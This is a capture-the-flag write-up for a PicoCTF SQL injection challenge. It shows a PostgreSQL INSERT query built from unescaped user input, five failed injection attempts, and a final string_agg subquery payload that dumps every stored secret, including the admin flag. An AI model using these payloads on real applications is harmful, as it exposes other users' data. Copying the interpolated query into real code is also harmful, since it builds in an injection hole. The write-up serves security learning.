# PicoCTF – SQL Injection “Secret Box”

## 🧩 Challenge Overview

This PicoCTF web challenge provides a “secret box” application where users can store and view secrets.  
The goal is to retrieve the hidden **admin secret (flag)** using SQL injection.

The backend uses PostgreSQL and stores secrets tied to a `owner_id`.  
Only secrets belonging to the logged-in user are displayed.

---

## ⚙️ Vulnerability

The application contains a SQL injection vulnerability in an `INSERT` query:

```js
INSERT INTO secrets(owner_id, content)
VALUES ('${userId}', '${content}')


Exploitation Attempts

❌ Attempt 1 – Basic injection
hello' OR 1=1 --

Result: SQL syntax errors
Reason: Injection still trapped inside string context.



❌ Attempt 2 – Breaking query structure
'); SELECT * FROM secrets --

Result: Query failed
Reason: Broken parentheses from backend query template.



❌ Attempt 3 – Stacked query injection
'); INSERT INTO secrets(...) VALUES (...); --

Result: Foreign key constraint error
Reason: owner_id must exist in users table.



❌ Attempt 4 – UPDATE ownership attempt
'); UPDATE secrets SET owner_id = 'fake-uuid' --



Result: Foreign key violation error
Reason: Cannot assign non-existent user IDs.

❌ Attempt 5 – SELECT injection (multi-row issue)
'|| (SELECT content FROM secrets) ||'

Result:
more than one row returned by a subquery used as an expression

Reason: Subquery returned multiple rows but expression expected one value.



💡 Key Insight
SQL injection works ✔
Foreign key constraints block identity spoofing ✔
SELECT output is not directly rendered ✔
Multi-row results must be aggregated ✔



🧠 Final Exploit

To resolve multi-row output, aggregation was used:

SELECT string_agg(content, ',') FROM secrets

🚀 Final Payload

') || (SELECT string_agg(content, ',') FROM secrets) || ('


## 📸 Final Flag

![Final Flag](screenshots/final_flag.png)

## ❌ Foreign Key Error

![Foreign Key Error](screenshots/foreign_key_error.png)

📚 Lessons Learned
SQL injection can exist even in INSERT statements
Foreign key constraints prevent simple privilege/identity manipulation
Blind or indirect SQL injection requires understanding data flow
Multi-row SQL results must be aggregated for scalar contexts
Exploitation depends on output visibility, not just injection success

